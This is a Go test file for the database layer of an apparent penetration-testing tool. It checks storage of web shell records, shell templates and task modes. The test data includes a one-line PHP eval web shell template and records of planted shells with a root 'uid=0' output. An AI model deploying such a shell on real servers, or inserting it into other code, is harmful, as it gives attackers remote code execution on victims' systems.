package db

import (
	"testing"
	"time"
)

func TestWebShellCRUD(t *testing.T) {
	d, err := Open(testDSN(t))
	if err != nil {
		t.Fatalf("SQLite unavailable (%v)", err)
	}
	defer d.Close()

	created, err := d.CreateWebShell(&WebShell{
		TaskID:    42,
		Name:      "demo php",
		Filename:  "shell.php",
		URL:       "http://203.0.113.10/uploads/x.php",
		Language:  "php",
		Tool:      "chopper",
		Protocol:  "raw",
		Param:     "pass",
		SecretKey: "",
		Payload:   []byte("encoded-blob"),
		Headers:   map[string]string{"X-Test": "1"},
		LocalPath: "shells/42/x.php",
		Status:    "",
	})
	if err != nil {
		t.Fatalf("CreateWebShell: %v", err)
	}
	if created.ID <= 0 || created.Method != "POST" || created.Status != "generated" {
		t.Fatalf("defaults not applied: %+v", created)
	}
	if created.Headers["X-Test"] != "1" {
		t.Fatalf("headers round trip failed: %+v", created.Headers)
	}
	if !created.HasPayload || created.Filename != "shell.php" || string(created.Payload) != "encoded-blob" {
		t.Fatalf("payload/filename round trip failed: %+v", created)
	}

	got, err := d.GetWebShell(created.ID)
	if err != nil || got == nil || got.Name != "demo php" {
		t.Fatalf("GetWebShell = %+v, %v", got, err)
	}

	other, err := d.CreateWebShell(&WebShell{TaskID: 7, Name: "other", Protocol: "behinder", SecretKey: "0123456789abcdef"})
	if err != nil {
		t.Fatalf("CreateWebShell other: %v", err)
	}
	list, err := d.ListWebShells(42)
	if err != nil {
		t.Fatalf("ListWebShells(42): %v", err)
	}
	if len(list) != 1 || list[0].ID != created.ID {
		t.Fatalf("task-scoped list = %+v", list)
	}
	all, err := d.ListWebShells(0)
	if err != nil || len(all) < 2 {
		t.Fatalf("global list len=%d err=%v", len(all), err)
	}

	created.Name = "renamed"
	created.URL = "http://203.0.113.10/uploads/y.php"
	created.Headers = map[string]string{"Cookie": "a=b"}
	updated, err := d.UpdateWebShell(created)
	if err != nil || updated.Name != "renamed" || updated.Headers["Cookie"] != "a=b" {
		t.Fatalf("UpdateWebShell = %+v, %v", updated, err)
	}
	if !updated.HasPayload || string(updated.Payload) != "encoded-blob" {
		t.Fatalf("UpdateWebShell must preserve payload: %+v", updated)
	}

	if err := d.TouchWebShell(created.ID, "connected", "uid=0(root)"); err != nil {
		t.Fatalf("TouchWebShell: %v", err)
	}
	got, _ = d.GetWebShell(created.ID)
	if got.Status != "connected" || got.LastOutput != "uid=0(root)" || got.LastCheck == nil {
		t.Fatalf("touch not persisted: %+v", got)
	}

	if err := d.DeleteWebShell(created.ID); err != nil {
		t.Fatalf("DeleteWebShell: %v", err)
	}
	if got, _ := d.GetWebShell(created.ID); got != nil {
		t.Fatalf("deleted row still readable: %+v", got)
	}
	_ = d.DeleteWebShell(other.ID)
}

func TestWebShellTemplateCRUD(t *testing.T) {
	d, err := Open(testDSN(t))
	if err != nil {
		t.Fatalf("SQLite unavailable (%v)", err)
	}
	defer d.Close()

	suffix := time.Now().UnixNano()
	tmpl, err := d.CreateWebShellTemplate(&WebShellTemplate{
		Name:    "My Eval Shell " + itoa(suffix),
		Content: `<?php @eval($_POST['{{password}}']);?>`,
	})
	if err != nil {
		t.Fatalf("CreateWebShellTemplate: %v", err)
	}
	if tmpl.NKey == "" || tmpl.Language != "php" || tmpl.Protocol != "raw" || tmpl.Ext != "php" {
		t.Fatalf("defaults not applied: %+v", tmpl)
	}
	got, err := d.GetWebShellTemplate(tmpl.ID)
	if err != nil || got == nil || got.Content != tmpl.Content {
		t.Fatalf("GetWebShellTemplate = %+v, %v", got, err)
	}
	list, err := d.ListWebShellTemplates()
	if err != nil {
		t.Fatalf("ListWebShellTemplates: %v", err)
	}
	found := false
	for _, item := range list {
		if item.ID == tmpl.ID {
			found = true
		}
	}
	if !found {
		t.Fatalf("template %d not listed", tmpl.ID)
	}
	if err := d.DeleteWebShellTemplate(tmpl.ID); err != nil {
		t.Fatalf("DeleteWebShellTemplate: %v", err)
	}
	if _, err := d.CreateWebShellTemplate(&WebShellTemplate{Name: "empty"}); err == nil {
		t.Fatal("expected error for empty template content")
	}
}

func TestTaskModePersistedAndNormalized(t *testing.T) {
	d, err := Open(testDSN(t))
	if err != nil {
		t.Fatalf("SQLite unavailable (%v)", err)
	}
	defer d.Close()

	shellTask, err := d.CreateTaskWithOptions("shell workbench task", "target http://203.0.113.10", TaskCreateOptions{Mode: "shell"})
	if err != nil {
		t.Fatalf("create shell task: %v", err)
	}
	pentestTask, err := d.CreateTaskWithOptions("normal task", "target http://203.0.113.11", TaskCreateOptions{})
	if err != nil {
		t.Fatalf("create pentest task: %v", err)
	}
	if shellTask.Mode != TaskModeShell || pentestTask.Mode != TaskModePentest {
		t.Fatalf("modes: shell=%q pentest=%q", shellTask.Mode, pentestTask.Mode)
	}
	list, err := d.ListTasks()
	if err != nil {
		t.Fatalf("ListTasks: %v", err)
	}
	modes := map[int64]string{}
	for _, item := range list {
		modes[item.ID] = item.Mode
	}
	if modes[shellTask.ID] != TaskModeShell || modes[pentestTask.ID] != TaskModePentest {
		t.Fatalf("ListTasks modes = %+v", modes)
	}
	if _, err := d.CreateTaskWithOptions("bad task", "target x", TaskCreateOptions{Mode: "rootkit"}); err == nil {
		t.Fatal("expected invalid mode error")
	}
	if m, err := NormalizeTaskMode(" Shell "); err != nil || m != TaskModeShell {
		t.Fatalf("NormalizeTaskMode = %q, %v", m, err)
	}
}

func itoa(n int64) string {
	if n == 0 {
		return "0"
	}
	neg := n < 0
	if neg {
		n = -n
	}
	var buf [20]byte
	i := len(buf)
	for n > 0 {
		i--
		buf[i] = byte('0' + n%10)
		n /= 10
	}
	if neg {
		i--
		buf[i] = '-'
	}
	return string(buf[i:])
}
